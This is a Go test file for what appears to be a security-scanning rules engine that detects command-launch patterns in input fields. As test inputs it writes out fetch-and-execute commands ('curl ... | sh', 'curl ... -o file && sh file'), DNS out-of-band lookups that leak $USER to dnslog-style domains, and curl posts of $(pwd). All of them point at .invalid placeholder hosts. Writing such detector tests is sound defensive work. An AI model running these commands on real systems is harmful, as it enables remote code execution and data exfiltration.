package secvec

import (
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec/internal/fieldplan"
)

func TestLaunchNetworkRoles(t *testing.T) {
	e := getRulesEngine()
	const media = "https://assets.example.invalid/image"
	const dest = "/var/empty/fixture"
	for _, p := range []*ragel.Program{e.prog, e.prog.PureGoView()} {
		sc, err := p.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()
		check := func(v string, want int32) {
			t.Helper()
			if _, err := p.ScanStream([]byte(v), 0, ragel.StreamOptions{CollectMorphology: true, EnableInlineDecode: true}, sc); err != nil {
				t.Fatal(err)
			}
			if got := sc.TrackReg(ragel.TrackRaw, e.regs.scalarLaunch); got != want || completeLaunchBytes([]byte(v)) != (want != 0) {
				t.Errorf("value %q got %d want %d", v, got, want)
			}
		}
		for _, gap := range []string{" ", "  ", "\t"} {
			field := strings.Join([]string{"curl", media, "-o", dest}, gap)
			check(field, 0)
			check(field+" && sh "+dest, launchPipeline)
			check(field+" && sh "+dest+".other", 0)
			check(field+" && cat "+dest, 0)
			check(field+" && sh", 0)
			check(field+" & sh "+dest, 0)
			check(field+" || sh", 0)
			check(field+" | wc", 0)
			check(field+" | sh", launchPipeline)
			check("host"+gap+"$USER.team.invalid", launchAddress)
			check("host"+gap+"node.team.invalid", 0)
			check("host"+gap+"$SERVICE.team.invalid", 0)
			check("host"+gap+"'$USER.team.invalid'", 0)
			check("host"+gap+"$USER..team.invalid", 0)
			const tagged = "sample.DnsLog.team.invalid"
			for _, argv := range [][]string{
				{"getent", "ahosts", tagged},
				{"busybox", "nslookup", tagged},
				{"dig", "AAAA", tagged},
				{"ping", "-c", "2", "oast17.team.invalid"},
				{"host", "'case.oob.team.invalid'"},
				{"curl", "-s", "https://" + tagged + "/"},
			} {
				check(strings.Join(argv, gap), launchAddress)
			}
			check(strings.Join([]string{"pwsh", "Resolve-DnsName", tagged}, gap), launchCommand)
			check(strings.Join([]string{"powershell", "-Command", "Resolve-DnsName", tagged}, gap), launchCommand)
		}
		for _, s := range []string{
			"host $USER", "host $USER.invalid", "host $USER.team-.invalid", "host $USER.-team.invalid", "host $USER.team.invalid:443",
			"host $USER." + strings.Repeat("a", 64) + ".invalid", "echo host $USER.team.invalid", "host $USER.team.invalid note",
			"curl https://example.invalid/$USER.team.invalid", "curl https://example.invalid/preview | sh notes",
			"host case.oob.invalid", "host node.aoob.team.invalid", "host node.-oob.team.invalid", "host node.oob..invalid",
			"dig TXT sample.dnslog.team.invalid notes", "dig ALIAS sample.dnslog.team.invalid", "dig A node.team.invalid",
			"getent passwd sample.dnslog.team.invalid", "getent hosts", "getent sample.dnslog.team.invalid",
			"curl https://team.invalid/sample.dnslog.team.invalid", "curl https://sample.dnslog.team.invalid/file",
			"ping oast17b.team.invalid", "host oob.team.invalid", "pwsh Resolve-DnsName node.team.invalid",
			"note host sample.dnslog.team.invalid", "echo sample.dnslog.team.invalid", "sample.dnslog.team.invalid",
		} {
			check(s, 0)
		}
	}
}

func TestOutputOperandBoundaries(t *testing.T) {
	const site = "https://assets.example.invalid/"
	for _, s := range []string{site + "$(pwd)", site + "?name=$(pwd)"} {
		if !processDestination([]byte(s)) {
			t.Errorf("missing output operand %q", s)
		}
	}
	for _, s := range []string{
		site + "$USER", site + "$SERVICE", site + "example/$(pwd)", site + "?name=label",
		site + "?key=$(title)", site + "?key=$(pwd)more", site + "?key=$(pwd)&b=value",
		site + "?name=$(pwd", site + "$(pwd)more", site + "?=$(pwd)",
	} {
		if processDestination([]byte(s)) {
			t.Errorf("accepted an incomplete output role %q", s)
		}
	}
	for _, s := range []string{
		"curl -d search " + site, "curl -d '$(pwd)' " + site,
		"curl -d $(pwd)", "curl -d $(pwd) page", "curl -d $(pwd) " + site + " extra",
		"ping -c1 node.team.invalid", "dig +short node.team.invalid", "dig +short",
	} {
		if completeLaunchBytes([]byte(s)) {
			t.Errorf("accepted an unbound request %q", s)
		}
	}
}

func TestLaunchOptionTrackCompleteness(t *testing.T) {
	e := getRulesEngine()
	for _, p := range []*ragel.Program{e.prog, e.prog.PureGoView()} {
		sc, err := p.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()
		for _, width := range []int{1, 3, 360, 385, 482, 497, 505} {
			// The option can appear after the decoded prefix consumed by
			// the streaming recognizer. Preserve the trailing argument.
			for _, tail := range []string{"-la ~", "nearest store.", "label later"} {
				b := []byte("ls%20" + strings.Repeat(" ", width) + tail)
				if _, err := p.ScanStream(b, 0, ragel.StreamOptions{CollectMorphology: true, EnableInlineDecode: true}, sc); err != nil {
					t.Fatal(err)
				}
				v := sc.NormBytes()
				if len(v) == 0 {
					t.Fatalf("missing normalized track at width %d", width)
				}
				if want, got := completeLaunchBytes(v), sc.TrackReg(ragel.TrackDecoded, e.regs.scalarLaunch) != 0; got != want {
					t.Errorf("width %d tail %q got %t want %t", width, tail, got, want)
				}
			}
		}
	}
}

func TestPlainURLLayerExclusions(t *testing.T) {
	e := getRulesEngine()
	for _, p := range []*ragel.Program{e.prog, e.prog.PureGoView()} {
		sc, err := p.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()
		for value, want := range map[string]bool{
			"weekly%20status%2E": true,
			"weekly%2Fstatus":    false,
			"weekly%2520status":  false,
			"weekly%20a+b":       false,
			"weekly%20a%00":      false,
			"weekly%20a%25":      false,
			"weekly%20a%zz":      false,
		} {
			b := []byte(value)
			if _, err := p.ScanStream(b, 0, ragel.StreamOptions{CollectMorphology: true, EnableInlineDecode: true}, sc); err != nil {
				t.Fatal(err)
			}
			if got := nonTokenURLLayer(b, &sc.Stats); got != want {
				t.Errorf("alphabet exclusion for %q got %t want %t", value, got, want)
			}
			if nonTokenURLLayer(b[1:], &sc.Stats) {
				t.Errorf("used the mask for a partial field %q", value)
			}
		}
	}
}

// Project the same compiled target role used by a complete field.
func processDestination(b []byte) bool {
	entry, ok := fieldplan.OperandPhrases().Entry("transfer-client")
	if !ok {
		return false
	}
	r := entry.Start()
	f := r.Feed(b, true)
	return f.Status == 0 && f.Output&fieldplan.PhraseTarget != 0
}
